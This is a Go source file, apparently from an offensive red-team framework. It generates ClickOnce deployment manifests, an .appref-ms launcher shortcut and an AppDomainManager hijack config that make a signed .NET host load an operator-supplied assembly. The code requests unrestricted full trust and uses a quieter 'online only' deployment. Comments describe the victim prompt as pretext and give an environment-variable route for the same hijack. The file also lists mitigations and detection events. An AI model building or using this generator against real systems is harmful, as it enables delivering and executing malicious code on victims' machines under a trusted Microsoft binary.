// Package clickonce generates the XML of a ClickOnce deployment and the
// .appref-ms shortcut that launches it (T1127.002), plus the .exe.config that
// turns a signed .NET host into an AppDomainManager loader (T1574.014).
//
// THIS IS A SPIKE, AND THE QUESTION IT EXISTS TO ANSWER IS WHETHER AN UNSIGNED
// MANIFEST RUNS AT ALL. Everything below is pure XML and can be generated in
// Go, but a real ClickOnce deployment is normally SIGNED: the manifests carry
// an XML digital signature (and the application manifest additionally embeds a
// per-file hash list). Microsoft's tooling signs them with an Authenticode
// certificate. Nothing in this repository can mount a VHD or run a .NET host,
// so whether Windows' TrustManager accepts an unsigned deployment — and what
// prompt the victim sees when it does — is a question that has to be answered
// on a Windows host. The generator exists so that experiment is one build away
// instead of a morning of XML.
//
// WHAT THIS PROJECT CANNOT SUPPLY, AND WHY THAT IS NOT A BUG HERE:
//
//   - A SIGNED MICROSOFT .NET HOST EXECUTABLE. ClickOnce runs an assembly, and
//     the technique's whole value is that the assembly is a Microsoft-signed
//     one with a hijacked AppDomainManager beside it. Third-party signed
//     binaries are never committed to this repository, so the operator supplies
//     the host and this package hashes whatever it is given.
//   - A MANAGED PAYLOAD DLL. There is no C# toolchain here — no csc, no
//     AppDomainManager implementation, nothing that emits CIL. The config this
//     package writes NAMES an assembly; producing it is the operator's job, the
//     same split the privesc module makes for memory-corruption CVEs.
//   - MANIFEST SIGNING. XML-DSig with an RSA key is implementable in Go, but it
//     is only worth doing once the unsigned path has been measured: if an
//     unsigned deployment is refused outright, signing is mandatory and the
//     shape of the work is different.
//
// SO WHAT IS HERE IS DELIBERATELY THE CHEAP HALF: correct manifests, correct
// hashes, a correct .appref-ms, and a correct AppDomainManager config — with
// every claim about what they achieve left for the measurement.
package clickonce

import (
	"crypto/sha256"
	"encoding/base64"
	"encoding/xml"
	"errors"
	"fmt"
	"path"
	"strings"
	"unicode/utf16"
)

// File is one file of the deployment.
type File struct {
	// Name is the path inside the deployment, forward-slashed.
	Name string
	Data []byte
	// EntryPoint marks the assembly ClickOnce executes. Exactly one file must
	// carry it.
	EntryPoint bool
}

// Options configures a deployment.
type Options struct {
	// Name is the application identity name, e.g. "Updater". It appears in the
	// prompt the victim sees, so it is part of the pretext.
	Name string
	// Version is the four-part assembly version. Defaults to 1.0.0.0.
	Version string
	// Publisher and Product appear in the ClickOnce install prompt.
	Publisher string
	Product   string
	// DeployURL is the base URL the deployment is served from, e.g.
	// "https://cdn.example.com/update". The manifests reference it absolutely,
	// because that is what the .appref-ms resolves against.
	DeployURL string
	// Files are the deployment's payload files.
	Files []File

	// AppDomainManagerAssembly and AppDomainManagerType name the managed
	// assembly that the host loads INSTEAD of starting normally (T1574.014).
	// Both empty means no .exe.config is produced.
	AppDomainManagerAssembly string
	AppDomainManagerType     string
}

// Artifact is one generated file.
type Artifact struct {
	Name string
	Data []byte
	// Note says what the file is for and where it goes.
	Note string
}

// Techniques are the ATT&CK IDs this capability maps to.
func Techniques() []string {
	return []string{"T1127.002", "T1574.014", "T1204.002"}
}

// RestGaps is the honesty surface.
func RestGaps() []string {
	return []string{
		"THE MANIFESTS ARE UNSIGNED, and whether an unsigned ClickOnce deployment installs at all — and what prompt it shows — was NOT measured from this repository. That is the question this generator exists to let you answer on a Windows host. Visual Studio and mage.exe sign both manifests with an Authenticode certificate.",
		"NO HOST EXECUTABLE IS SUPPLIED. The technique's value is a Microsoft-signed .NET host with a hijacked AppDomainManager beside it; third-party signed binaries are never committed here, so you supply the host and this hashes whatever it is given.",
		"NO MANAGED PAYLOAD DLL. There is no C# toolchain in this repository. The .exe.config NAMES an assembly; building it is yours, the same split the privesc module makes for memory-corruption CVEs.",
		"ClickOnce from the internet can be switched off with ONE registry value — HKLM\\SOFTWARE\\Microsoft\\.NETFramework\\Security\\TrustManager\\PromptingLevel, Internet=Disabled (ATT&CK M1042/M1021) — and in a hardened environment it often is.",
		"BOTH HALVES ARE CATALOGUED WITH DETECTION STRATEGIES: T1127.002 → DET0191 (dfsvc.exe spawning unexpected children or loading unsigned modules; Sysmon EID 7 + Security 4688) and T1574.014 → DET0517 (config tampering plus unsigned .NET module loads). This is not a quiet technique; it is a trusted-proxy technique.",
		"The .appref-ms is only a POINTER. It carries a deployment URL and an application identity and does nothing on its own — the deployment it names has to be reachable.",
		"No .NET Framework version negotiation, no prerequisites, no update policy, no trustUrlParameters. The manifests are the minimum that expresses the technique.",
	}
}

// Generate produces the deployment artefacts.
func Generate(o Options) ([]Artifact, error) {
	name := sanitiseName(o.Name)
	if name == "" {
		return nil, errors.New("clickonce: an application name is required — it is what the victim sees in the prompt")
	}
	if len(o.Files) == 0 {
		return nil, errors.New("clickonce: no files in the deployment")
	}
	ver := strings.TrimSpace(o.Version)
	if ver == "" {
		ver = "1.0.0.0"
	}
	if n := strings.Count(ver, ".") + 1; n != 4 {
		return nil, fmt.Errorf("clickonce: version %q must have four parts (ClickOnce compares them)", ver)
	}
	deploy := strings.TrimRight(strings.TrimSpace(o.DeployURL), "/")
	if deploy == "" {
		return nil, errors.New("clickonce: a deployment URL is required — the .appref-ms resolves against it")
	}

	var entry string
	for _, f := range o.Files {
		if f.EntryPoint {
			if entry != "" {
				return nil, fmt.Errorf("clickonce: two entry points (%s and %s)", entry, f.Name)
			}
			entry = path.Clean(strings.ReplaceAll(f.Name, "\\", "/"))
		}
	}
	if entry == "" {
		return nil, errors.New("clickonce: no file marked as the entry point — ClickOnce needs the assembly to execute")
	}

	appManifest := name + ".exe.manifest"
	depManifest := name + ".application"

	app, err := applicationManifest(o, name, ver, entry)
	if err != nil {
		return nil, err
	}
	dep, err := deploymentManifest(o, name, ver, deploy, appManifest, app)
	if err != nil {
		return nil, err
	}

	out := []Artifact{
		{Name: appManifest, Data: app,
			Note: "APPLICATION manifest. Lists every deployment file with its SHA-256 and size; " +
				"ClickOnce refuses a file whose hash does not match. Serve it beside the files."},
		{Name: depManifest, Data: dep,
			Note: "DEPLOYMENT manifest — the .application the victim opens. References the " +
				"application manifest above by hash, so regenerate both together."},
		{Name: name + ".appref-ms", Data: apprefMS(deploy, depManifest, name, ver),
			Note: "Shortcut form (LOLBAS dfsvc.exe). UTF-16LE with a BOM, one line, no newline. " +
				"Only a pointer: the deployment it names has to be reachable."},
	}

	if o.AppDomainManagerAssembly != "" || o.AppDomainManagerType != "" {
		if o.AppDomainManagerAssembly == "" || o.AppDomainManagerType == "" {
			return nil, errors.New("clickonce: AppDomainManager needs BOTH an assembly and a type name")
		}
		out = append(out, Artifact{
			Name: path.Base(entry) + ".config",
			Data: appDomainManagerConfig(o.AppDomainManagerAssembly, o.AppDomainManagerType),
			Note: "AppDomainManager hijack config (T1574.014). Goes beside the host executable. " +
				"The two environment variables APPDOMAIN_MANAGER_ASM and APPDOMAIN_MANAGER_TYPE " +
				"do the same thing without a file, and need no ClickOnce at all.",
		})
	}
	return out, nil
}

// ── application manifest ─────────────────────────────────────────────────────

func applicationManifest(o Options, name, ver, entry string) ([]byte, error) {
	var b strings.Builder
	b.WriteString(xml.Header)
	b.WriteString(`<asmv1:assembly xsi:schemaLocation="urn:schemas-microsoft-com:asm.v1 assembly.adaptive.xsd" manifestVersion="1.0"` +
		` xmlns:asmv1="urn:schemas-microsoft-com:asm.v1" xmlns:asmv2="urn:schemas-microsoft-com:asm.v2"` +
		` xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:dsig="http://www.w3.org/2000/09/xmldsig#">` + "\n")
	fmt.Fprintf(&b, `  <asmv1:assemblyIdentity name="%s.exe" version="%s" publicKeyToken="0000000000000000" language="neutral" processorArchitecture="msil" type="win32" />`+"\n",
		esc(name), esc(ver))
	fmt.Fprintf(&b, `  <description asmv2:iconFile="" xmlns="urn:schemas-microsoft-com:asm.v1" />`+"\n")
	fmt.Fprintf(&b, `  <asmv2:entryPoint name="%s">`+"\n", esc(name))
	fmt.Fprintf(&b, `    <asmv2:assemblyIdentity name="%s" version="%s" />`+"\n", esc(strings.TrimSuffix(path.Base(entry), ".exe")), esc(ver))
	fmt.Fprintf(&b, `    <asmv2:commandLine file="%s" parameters="" />`+"\n", esc(path.Base(entry)))
	b.WriteString("  </asmv2:entryPoint>\n")
	// FULL TRUST. ClickOnce's default is a restricted zone-derived permission
	// set, and a payload that needs anything at all fails inside it — which is
	// the behaviour this request exists to change, and also the thing that makes
	// the install prompt louder.
	b.WriteString(`  <asmv2:trustInfo>` + "\n" +
		`    <asmv2:security>` + "\n" +
		`      <asmv2:applicationRequestMinimum>` + "\n" +
		`        <asmv2:PermissionSet Unrestricted="true" ID="Custom" SameSite="site" />` + "\n" +
		`        <asmv2:defaultAssemblyRequest permissionSetReference="Custom" />` + "\n" +
		`      </asmv2:applicationRequestMinimum>` + "\n" +
		`    </asmv2:security>` + "\n" +
		`  </asmv2:trustInfo>` + "\n")

	for _, f := range o.Files {
		n := strings.ReplaceAll(path.Clean(strings.ReplaceAll(f.Name, "\\", "/")), "/", "\\")
		sum := sha256.Sum256(f.Data)
		fmt.Fprintf(&b, `  <asmv2:file name="%s" size="%d">`+"\n", esc(n), len(f.Data))
		b.WriteString(`    <asmv2:hash>` + "\n" +
			`      <dsig:Transforms><dsig:Transform Algorithm="urn:schemas-microsoft-com:HashTransforms.Identity" /></dsig:Transforms>` + "\n" +
			`      <dsig:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256" />` + "\n")
		fmt.Fprintf(&b, `      <dsig:DigestValue>%s</dsig:DigestValue>`+"\n", base64.StdEncoding.EncodeToString(sum[:]))
		b.WriteString("    </asmv2:hash>\n  </asmv2:file>\n")
	}
	b.WriteString("</asmv1:assembly>\n")
	return []byte(b.String()), nil
}

// ── deployment manifest ──────────────────────────────────────────────────────

func deploymentManifest(o Options, name, ver, deploy, appManifest string, app []byte) ([]byte, error) {
	sum := sha256.Sum256(app)
	var b strings.Builder
	b.WriteString(xml.Header)
	b.WriteString(`<asmv1:assembly xsi:schemaLocation="urn:schemas-microsoft-com:asm.v1 assembly.adaptive.xsd" manifestVersion="1.0"` +
		` xmlns:asmv1="urn:schemas-microsoft-com:asm.v1" xmlns:asmv2="urn:schemas-microsoft-com:asm.v2"` +
		` xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:dsig="http://www.w3.org/2000/09/xmldsig#">` + "\n")
	fmt.Fprintf(&b, `  <asmv1:assemblyIdentity name="%s.application" version="%s" publicKeyToken="0000000000000000" language="neutral" processorArchitecture="msil" xmlns="urn:schemas-microsoft-com:asm.v1" />`+"\n",
		esc(name), esc(ver))
	fmt.Fprintf(&b, `  <description asmv2:publisher="%s" asmv2:product="%s" xmlns="urn:schemas-microsoft-com:asm.v1" />`+"\n",
		esc(firstNonEmpty(o.Publisher, name)), esc(firstNonEmpty(o.Product, name)))
	// NO <subscription> and NO <install>: an "online only" application runs
	// straight from the URL without appearing in Programs and Features, which is
	// both quieter and the shape every write-up of this technique uses.
	b.WriteString(`  <deployment install="false" mapFileExtensions="true" />` + "\n")
	b.WriteString(`  <compatibleFrameworks xmlns="urn:schemas-microsoft-com:clickonce.v2">` + "\n" +
		`    <framework targetVersion="4.0" profile="Full" supportedRuntime="4.0.30319" />` + "\n" +
		`  </compatibleFrameworks>` + "\n")
	fmt.Fprintf(&b, `  <dependency>`+"\n"+
		`    <dependentAssembly dependencyType="install" codebase="%s" size="%d">`+"\n",
		esc(appManifest), len(app))
	fmt.Fprintf(&b, `      <assemblyIdentity name="%s.exe" version="%s" publicKeyToken="0000000000000000" language="neutral" processorArchitecture="msil" type="win32" />`+"\n",
		esc(name), esc(ver))
	b.WriteString(`      <hash>` + "\n" +
		`        <dsig:Transforms><dsig:Transform Algorithm="urn:schemas-microsoft-com:HashTransforms.Identity" /></dsig:Transforms>` + "\n" +
		`        <dsig:DigestMethod Algorithm="http://www.w3.org/2001/04/xmlenc#sha256" />` + "\n")
	fmt.Fprintf(&b, `        <dsig:DigestValue>%s</dsig:DigestValue>`+"\n", base64.StdEncoding.EncodeToString(sum[:]))
	b.WriteString("      </hash>\n    </dependentAssembly>\n  </dependency>\n")
	b.WriteString("</asmv1:assembly>\n")
	return []byte(b.String()), nil
}

// ── .appref-ms ───────────────────────────────────────────────────────────────

// apprefMS builds the shortcut file.
//
// UTF-16LE WITH A BOM AND NO TRAILING NEWLINE, which is not a style choice: the
// file is read as a single line and a stray newline or UTF-8 encoding makes
// dfsvc reject it. The format is the deployment URL, a '#', and the application
// identity — exactly the identity in the deployment manifest, or nothing
// resolves.
func apprefMS(deploy, depManifest, name, ver string) []byte {
	line := fmt.Sprintf("%s/%s#%s.application, Culture=neutral, PublicKeyToken=0000000000000000, processorArchitecture=msil",
		deploy, depManifest, name)
	u := utf16.Encode([]rune(line))
	out := make([]byte, 0, 2+len(u)*2)
	out = append(out, 0xFF, 0xFE) // BOM
	for _, c := range u {
		out = append(out, byte(c), byte(c>>8))
	}
	return out
}

// ── AppDomainManager config ──────────────────────────────────────────────────

// appDomainManagerConfig is the .exe.config that makes a .NET host load an
// arbitrary assembly before its own entry point runs.
//
// WORTH NOTING SEPARATELY FROM CLICKONCE: this needs no deployment at all. Drop
// it beside any signed .NET executable the operator can write next to, or set
// APPDOMAIN_MANAGER_ASM and APPDOMAIN_MANAGER_TYPE in the environment and skip
// the file. ClickOnce is one way to get both files onto a host; it is not a
// requirement of the technique.
func appDomainManagerConfig(asm, typ string) []byte {
	return []byte(xml.Header +
		"<configuration>\n" +
		"  <runtime>\n" +
		"    <appDomainManagerAssembly value=\"" + esc(asm) + "\" />\n" +
		"    <appDomainManagerType value=\"" + esc(typ) + "\" />\n" +
		"  </runtime>\n" +
		"</configuration>\n")
}

// ── helpers ──────────────────────────────────────────────────────────────────

func esc(s string) string {
	var b strings.Builder
	if err := xml.EscapeText(&b, []byte(s)); err != nil {
		return ""
	}
	return b.String()
}

// sanitiseName keeps the identity usable as a filename and as an assembly name.
func sanitiseName(s string) string {
	var b strings.Builder
	for _, r := range strings.TrimSpace(s) {
		switch {
		case r >= 'a' && r <= 'z', r >= 'A' && r <= 'Z', r >= '0' && r <= '9', r == '_', r == '-', r == '.':
			b.WriteRune(r)
		case r == ' ':
			b.WriteRune('_')
		}
	}
	return strings.Trim(b.String(), ".")
}

func firstNonEmpty(a ...string) string {
	for _, s := range a {
		if strings.TrimSpace(s) != "" {
			return s
		}
	}
	return ""
}
